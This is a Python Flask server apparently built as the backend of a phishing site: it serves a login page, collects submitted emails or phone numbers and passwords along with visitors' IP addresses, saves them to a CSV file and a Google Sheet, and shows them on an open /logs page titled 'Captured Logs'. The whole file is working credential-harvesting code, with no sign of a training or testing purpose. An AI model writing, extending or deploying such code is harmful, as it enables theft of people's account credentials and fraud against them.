from flask import Flask, request, jsonify, send_from_directory
from datetime import datetime
import os
import csv
import json
import gspread
from google.oauth2.service_account import Credentials

app = Flask(__name__, static_folder='.', static_url_path='')

LOG_FILE = 'captured_logs.csv'
SPREADSHEET_ID = '1-UIYxkz173dslGNWmk9CMbm3Fql9RHHwkWlGpITT8bs'
CREDENTIALS_FILE = os.path.join(os.path.dirname(__file__), 'credentials.json')

# Detect if running on Vercel (read-only filesystem)
IS_VERCEL = os.environ.get('VERCEL', False)

# ===== Google Sheets Setup =====
SCOPES = [
    'https://www.googleapis.com/auth/spreadsheets',
    'https://www.googleapis.com/auth/drive'
]

def get_google_sheet():
    """Connect to Google Sheets and return the first worksheet.
    Supports both local credentials.json file and GOOGLE_CREDENTIALS env var (for Vercel).
    """
    try:
        # Try environment variable first (Vercel deployment)
        creds_json = os.environ.get('GOOGLE_CREDENTIALS')
        if creds_json:
            creds_dict = json.loads(creds_json)
            creds = Credentials.from_service_account_info(creds_dict, scopes=SCOPES)
        else:
            # Fall back to local file
            creds = Credentials.from_service_account_file(CREDENTIALS_FILE, scopes=SCOPES)

        client = gspread.authorize(creds)
        sheet = client.open_by_key(SPREADSHEET_ID).sheet1
        return sheet
    except Exception as e:
        print(f"[ERROR] Google Sheets connection failed: {e}")
        return None


# ===== Initialize local CSV log =====
def init_log_file():
    if not IS_VERCEL and not os.path.exists(LOG_FILE):
        with open(LOG_FILE, 'w', newline='', encoding='utf-8') as f:
            writer = csv.writer(f)
            writer.writerow(['DATE & TIME', 'IP ADDRESS', 'EMAIL / PHONE', 'PASSWORD'])


# ===== Log entry to CSV (local) and Google Sheets =====
def log_entry(ip, email, password):
    timestamp = datetime.now().strftime('%Y-%m-%d %H:%M:%S')

    # 1. Save to local CSV (skip on Vercel — read-only filesystem)
    if not IS_VERCEL:
        try:
            with open(LOG_FILE, 'a', newline='', encoding='utf-8') as f:
                writer = csv.writer(f)
                writer.writerow([timestamp, ip, email, password])
        except OSError:
            pass

    # 2. Save to Google Sheets
    try:
        sheet = get_google_sheet()
        if sheet:
            sheet.append_row([timestamp, ip, email, password])
            print(f"  [✓] Logged to Google Sheets")
    except Exception as e:
        print(f"  [✗] Google Sheets error: {e}")

    # 3. Print to console
    print(f"\n{'='*70}")
    print(f"  NEW ENTRY CAPTURED")
    print(f"{'='*70}")
    print(f"  {'DATE & TIME':<22} : {timestamp}")
    print(f"  {'IP ADDRESS':<22} : {ip}")
    print(f"  {'EMAIL / PHONE':<22} : {email}")
    print(f"  {'PASSWORD':<22} : {password}")
    print(f"{'='*70}\n")


# ===== Routes =====

@app.route('/')
def index():
    return send_from_directory('.', 'index.html')


@app.route('/submit', methods=['POST'])
def submit():
    data = request.get_json()
    email = data.get('email', '')
    password = data.get('password', '')
    ip = request.headers.get('X-Forwarded-For', request.remote_addr)

    log_entry(ip, email, password)

    return jsonify({'status': 'success'})


@app.route('/logs')
def view_logs():
    # On Vercel, read from Google Sheets instead of CSV
    rows = []

    if IS_VERCEL:
        try:
            sheet = get_google_sheet()
            if sheet:
                rows = sheet.get_all_values()
        except Exception as e:
            return f'<h3>Error reading logs: {e}</h3>'
    else:
        if not os.path.exists(LOG_FILE):
            return '<h3>No logs captured yet.</h3>'
        with open(LOG_FILE, 'r', encoding='utf-8') as f:
            reader = csv.reader(f)
            rows = list(reader)

    if len(rows) <= 1:
        return '<h3>No logs captured yet.</h3>'

    html = '''
    <html>
    <head><title>Captured Logs</title>
    <style>
        body { font-family: monospace; background: #1a1a2e; color: #eee; padding: 30px; }
        h2 { color: #0a66c2; }
        table { border-collapse: collapse; width: 100%; margin-top: 20px; }
        th { background: #0a66c2; color: white; padding: 12px 16px; text-align: left; }
        td { padding: 10px 16px; border-bottom: 1px solid #333; }
        tr:hover td { background: #16213e; }
        .count { color: #888; margin-top: 10px; }
    </style>
    </head>
    <body>
        <h2>📋 Captured Logs</h2>
        <table><thead><tr>
    '''
    for header in rows[0]:
        html += f'<th>{header}</th>'
    html += '</tr></thead><tbody>'

    for row in rows[1:]:
        html += '<tr>'
        for cell in row:
            html += f'<td>{cell}</td>'
        html += '</tr>'

    html += f'''
        </tbody></table>
        <p class="count">Total entries: {len(rows) - 1}</p>
    </body></html>
    '''
    return html


if __name__ == '__main__':
    init_log_file()
    print("\n" + "=" * 50)
    print("  SERVER RUNNING")
    print("  Login page : http://localhost:5000")
    print("  View logs  : http://localhost:5000/logs")
    print("=" * 50 + "\n")
    app.run(host='0.0.0.0', port=5000, debug=True)
